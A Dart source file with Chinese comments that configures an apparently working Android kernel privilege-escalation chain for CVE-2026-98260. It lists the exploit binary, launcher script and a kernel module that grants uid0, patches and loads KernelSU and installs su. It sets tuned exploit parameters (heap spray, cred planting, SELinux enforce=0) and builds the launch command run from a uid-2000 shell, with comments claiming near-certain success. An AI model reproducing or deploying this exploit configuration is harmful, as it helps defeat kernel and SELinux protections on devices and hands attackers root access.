/// CVE-2026-98260 独立路线（ONE_SHOT 一发全链）的设备侧 env / 命令 / 资产清单。
///
/// 单独一个文件是为了**可单测**：这些字符串拼错了只会在真机上暴露（en 名写错
/// ⇒ mrc34 的 getenv 读不到 ⇒ 静默退回默认值），与 `x645_env.dart` 同样的道理。
///
/// 依据（真机 5/5 全链成功，§176：
/// `docs/98260/2026-12-24_§176_单boot成功率_外来分配抢页_离线改进.md` §7–§9）
/// · host 侧脚本 `work/tmp/s174_chain_wsl.sh` 的 BASE（除下记覆盖项，逐字保留）
/// · 运行参数：ONE_SHOT=1 CHAIN_CAP=0 ATTEMPTS=30 MR_TIMEOUT=1800 STOP_ON_KSU=1
///   TRIPLE_COUNT=1 HALF_FALLBACK_AH=1 SLAB_MIN_MINE=28 FINIT_KO=/data/local/tmp/rk/module.ko
/// · PURITY_MIN=0 ⇒ cabB_lf2.sh **跳过** purity 看门狗循环（那是「外来进程抢页」的主因）
///
/// 注意：`mr_clone.p5h` 里写死了 `/data/local/tmp/magic/{ko_patch,ksu-template.ko,
/// syms_61258.txt,ksud_kernelsu.manager}` 与 `/data/local/tmp/rk/{module.ko,ksu_ready.ko}`，
/// 路径不能改（改了二进制找不到文件）。
library;

/// 设备侧目录（与 64560 路线共用 /data/local/tmp/rk）
const String k98260RkDir = '/data/local/tmp/rk';
const String k98260MagicDir = '/data/local/tmp/magic';

// —— mrc34 硬编码 / 约定的设备路径 ——
const String k98260Mrc34 = '$k98260RkDir/mrc34';
const String k98260CabB = '$k98260RkDir/cabB.sh';
const String k98260Tiny = '$k98260RkDir/tiny';
const String k98260FinitKo = '$k98260RkDir/module.ko';
const String k98260KsuReadyKo = '$k98260RkDir/ksu_ready.ko';
const String k98260KsuLoadLog = '$k98260RkDir/ksu_load.log';
const String k98260FinitLog = '$k98260RkDir/finit.log';
const String k98260KoPatch = '$k98260MagicDir/ko_patch';
const String k98260KsuTemplate = '$k98260MagicDir/ksu-template.ko';
const String k98260Syms = '$k98260MagicDir/syms_61258.txt';
const String k98260Ksud = '$k98260MagicDir/ksud_kernelsu.manager';

/// cabB.sh 的日志文件（TAG 决定文件名）
String chain98260CabLog(String tag) => '$k98260RkDir/cab_$tag.log';
String chain98260HelperLog(String tag) => '$k98260RkDir/cab_${tag}_h.log';
String chain98260Done(String tag) => '$k98260RkDir/cab_$tag.done';

/// 一个要部署到设备的资产（APK 内路径 → 设备路径）
class C98260Asset {
  /// APK asset key（rootBundle.load 用）
  final String asset;

  /// 设备上的绝对路径
  final String path;

  /// APK 内是否 gzip 存放（部署时解压）
  final bool gz;

  /// 是否按 64560 路线那样把模块名 `pwn4`→`pwnX` 唯一化（同一 boot 允许多次加载）
  final bool uniqueModuleName;

  const C98260Asset(this.asset, this.path,
      {this.gz = true, this.uniqueModuleName = false});
}

/// 98260 路线需要部署的全部资产（8 个）
///
/// | 设备路径 | 来源 | 作用 |
/// |---|---|---|
/// | /data/local/tmp/rk/mrc34 | assets/98260/mrc34.gz | mr_clone.p5h（ONE_SHOT 全链二进制） |
/// | /data/local/tmp/rk/cabB.sh | assets/98260/cabB.sh | 设备侧启动脚本（固定 env，跑 mrc34） |
/// | /data/local/tmp/rk/tiny | assets/98260/tiny | EXEC_TARGET（336B 死循环 stub，缩短 exec 路径） |
/// | /data/local/tmp/rk/module.ko | assets/module.ko | FINIT_KO（pwn4 模块：uid0 + 恢复 selinux initialized） |
/// | /data/local/tmp/magic/ksu-template.ko | assets/ksu_template.ko.gz | 官方 KSU v3.3.1 LKM（会被当场 ko_patch） |
/// | /data/local/tmp/magic/ko_patch | assets/98260/ko_patch.gz | 按本 boot slide 打 KSU 模块（vermagic + 225 SHN_ABS） |
/// | /data/local/tmp/magic/syms_61258.txt | assets/98260/syms_61258.txt | 符号 link 地址表（226 行，ko_patch 用） |
/// | /data/local/tmp/magic/ksud_kernelsu.manager | assets/98260/ksud_kernelsu.manager.gz | ksud late-load 用户态收尾（装 su） |
const List<C98260Asset> k98260Assets = [
  C98260Asset('assets/98260/mrc34.gz', k98260Mrc34),
  C98260Asset('assets/98260/cabB.sh', k98260CabB, gz: false),
  C98260Asset('assets/98260/tiny', k98260Tiny, gz: false),
  C98260Asset('assets/module.ko', k98260FinitKo,
      gz: false, uniqueModuleName: true),
  C98260Asset('assets/ksu_template.ko.gz', k98260KsuTemplate),
  C98260Asset('assets/98260/ko_patch.gz', k98260KoPatch),
  C98260Asset('assets/98260/syms_61258.txt', k98260Syms, gz: false),
  C98260Asset('assets/98260/ksud_kernelsu.manager.gz', k98260Ksud),
];

/// 「加载 KernelSU 模块」开关的 env 键（**占位名**，等 98260 worker 定最终名后只改这一处 + 测试）。
///
/// 语义（待新 mrc34 实现）：
///   · 开关**开**（默认）⇒ 照旧做 KSU 段（ko_patch → finit(ksu_ready.ko) → ksud 初始化 → su）；
///   · 开关**关** ⇒ mrc34 **跳过整个 KSU 段**，只做 ONE_SHOT 的 uid0 + enforce=0 + cap16。
///     ⇒ 关时才下发 `KSU_ENABLE=0`；开时不下发这个键（让 mrc34 用它的默认=开）。
const String k98260EnvKsuEnable = 'KSU_ENABLE';

/// KSU feature 强制覆盖的 env 键（**占位名**，等 98260 worker 定最终名后只改这一处 + 测试）。
///
/// 值是 finit_module 的 `force_feature=<值>` 里的那串，形式 `name:0/1[,name:0/1…]`。
/// 模块加载时生效（kernel/policy/feature.c 的 force_feature 参数；forced 的值会跳过 `.feature_config`）。
/// 当前只用它下「启用 su」开关：su 关 ⇒ `su_compat:0`；su 开 ⇒ 不下发。
const String k98260EnvKsuForceFeatures = 'KSU_FORCE_FEATURES';

/// 98260 路线参数（默认 = §176 验证过的那套：P373–P379 5/5 全链）
class Chain98260Params {
  /// 同一 boot 内最多打多少发（ATTEMPTS）。命中率 ≈24%（命中）→ cap16 ≈64%（无外来抢页）；
  /// 30 发 ⇒ cap16 概率 ≈ 1-(1-0.15)^30 ≈ 99%（§176 表）。
  final int attempts;

  /// 整发上限秒数（MR_TIMEOUT，传给 cabB.sh 里的 `timeout`）。
  final int mrTimeoutSec;

  /// 候选 slab 严格度（SLAB_MIN_MINE）。注：cabB.sh 里 `SLAB_MIN_MINE=$PURITY_MIN` 会覆盖，
  /// 而 PURITY_MIN=0（关看门狗）⇒ 实际下发 0（=不设下限）；保留该键以与真机配方逐字对齐。
  final int slabMinMine;

  /// finit 的自制模块路径（FINIT_KO）
  final String finitKo;

  /// 「加载 KernelSU 模块」开关（默认**开**；见 [k98260EnvKsuEnable]）。
  ///
  /// 关 ⇒ 跳过整个 KSU 段（不加载 kernelsu），只做 ONE_SHOT 的 uid0+enforce=0+cap16。
  /// 注：当前 mrc34 (p5h) 还不认识这个 env 键；等新 mrc34 给出最终 env 名后把 [k98260EnvKsuEnable] 改掉。
  final bool ksuEnabled;

  /// KSU feature 强制覆盖串（`name:0/1[,name:0/1…]`；空串 = 不下发）。
  ///
  /// 当前只用它下「启用 su」开关：su 关 ⇒ `su_compat:0`；su 开（默认）⇒ 空串（不下发）。
  final String ksuForceFeatures;

  const Chain98260Params({
    this.attempts = 30,
    this.mrTimeoutSec = 1800,
    this.slabMinMine = 28,
    this.finitKo = k98260FinitKo,
    this.ksuEnabled = true,
    this.ksuForceFeatures = '',
  });

  /// 与 §176 §6 / §9 的「真机验证清单」逐项一致
  static const Chain98260Params verified = Chain98260Params();
}

/// 98260 路线的设备侧 env（有序 map，**无重复键** —— 重复会让 getenv 取到哪一个是运气）。
///
/// 两部分合并：`s174_chain_wsl.sh` 的 BASE（§174 起一直用）+ §176 的 ONE_SHOT 运行参数。
/// 与原脚本的差异只有：BASE 里 `CHAIN_CAP=1`/`ATTEMPTS=2` 被下面的 `CHAIN_CAP=0`/`ATTEMPTS=30`
/// 覆盖（env 里后写者赢；这里直接合并成单值，避免歧义）。
Map<String, String> chain98260EnvMap({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) =>
    {
      'TAG': tag,
      // host 端 s174 在命令行上加的两个诊断 dump（P373 的日志就是带它们的）
      'RAW_STREAM_DUMP': '1',
      'READBACK_DUMP': '1',
      // —— s174_chain_wsl.sh 的 BASE ——
      'PLANT_BOTH_CRED': '0',
      'TILE_FILL_ALL': '0',
      'ANCHOR_MIN_SYSCALL': '0',
      'SELF_ANCHOR_PROBE': '1',
      'POSTREAP_DIFF': '0',
      'POSTREAP_INPROC': '0',
      'ANCHOR_FIRST': '1',
      'HOLD_MAX_S': '20',
      'FAST_REARM_ON_FREE': '1',
      'SELF_ANCHOR_PROC_SELF': '1',
      'HELPER_WAIT_MS': '0',
      'POSTREAP_STOP_SPRAY': '1',
      'NO_ORDER0_HALF': '1',
      'PC98260_POST_CHURN_WAIT_MS': '20000',
      'LEAK_TASK_OFFICIAL': '1',
      'LEAK_TASK_HELPER': '1',
      'HELPER_SELF_HOLD': '1',
      'SELF_FORK_ANCHOR': '1',
      'TASK_PICK': 'self_fork',
      'TASK_PICK_BY_TS_FIRST': '1',
      'SELF_HOLD_MON': '1',
      'MULTI_CRED_AT': '0x1e58',
      'TXQ_SELF': '0',
      'REALCRED_ZERO': '1',
      // ★ PURITY_MIN=0 ⇒ cabB.sh (cabB_lf2.sh) **跳过**每 0.3s fork grep/sed/tail 的看门狗循环
      //   （§176：那正是「命中后目标页被外来进程 mm_page_alloc 抢走」的主因）；
      //   因为 PMIN=0，cabB 传给 mrc34 的 SLAB_MIN_MINE 也是 0。
      'PURITY_MIN': '0',
      // —— §176 的 ONE_SHOT 运行参数（P373–P379 同款）——
      'ONE_SHOT': '1',
      'CHAIN_CAP': '0',
      'ATTEMPTS': '${p.attempts}',
      'MR_TIMEOUT': '${p.mrTimeoutSec}',
      'STOP_ON_KSU': '1',
      'TRIPLE_COUNT': '1',
      'HALF_FALLBACK_AH': '1',
      'SLAB_MIN_MINE': '${p.slabMinMine}',
      'FINIT_KO': p.finitKo,
      // 「加载 KernelSU 模块」开关（默认开）：关时下发 `KSU_ENABLE=0`（跳过整个 KSU 段）；
      // 开时**不下发**（让 mrc34 用默认=开）。
      if (!p.ksuEnabled) k98260EnvKsuEnable: '0',
      // 「启用 su」（su_compat feature）关时说 `KSU_FORCE_FEATURES=su_compat:0`；开时不下发。
      if (p.ksuForceFeatures.isNotEmpty)
        k98260EnvKsuForceFeatures: p.ksuForceFeatures,
    };

/// 设备侧 env 串（`k=v` 以空格分隔；值里不含空格）
String chain98260Env({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) {
  final m = chain98260EnvMap(tag: tag, p: p);
  return m.entries.map((e) => '${e.key}=${e.value}').join(' ');
}

/// 整链启动命令（Shizuku shell 以 uid 2000 执行；会阻塞到 cabB.sh 结束）。
///
/// 与 host 端 `s174_chain_wsl.sh` 的 `adb shell "cd /data/local/tmp/rk && env TAG=… … sh cabB.sh"`
/// 等价；另外多做了两件事：
///   · `rm -f` 清掉上一发的 `cab_<TAG>.log` / `ksu_load.log` / `finit.log` / `ksu_ready.ko`
///     （★ ksu_load.log 与 finit.log 是 mrc34 用 O_APPEND 打开的，不清会把上一次的
///     `KSU_FINIT ok=1` / `SU_ID_RC=0` 混进本次解析 ⇒ 假成功）；
///   · 末尾 `echo __RC=$?` 回传壳返回码（正常跑完是 0）。
String chain98260LaunchCmd({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) =>
    'cd $k98260RkDir && rm -f ${chain98260CabLog(tag)} ${chain98260HelperLog(tag)} '
    '${chain98260Done(tag)} $k98260KsuLoadLog $k98260FinitLog $k98260KsuReadyKo && '
    'env ${chain98260Env(tag: tag, p: p)} '
    'sh cabB.sh; echo __RC=\$?';

/// 语法上安全的 TAG（文件名 `cab_<TAG>.log` 用）：`p` + MMDD_HHMMSS
String new98260Tag([DateTime? now]) {
  final d = now ?? DateTime.now();
  String two(int v) => v.toString().padLeft(2, '0');
  return 'p${two(d.month)}${two(d.day)}_'
      '${two(d.hour)}${two(d.minute)}${two(d.second)}';
}
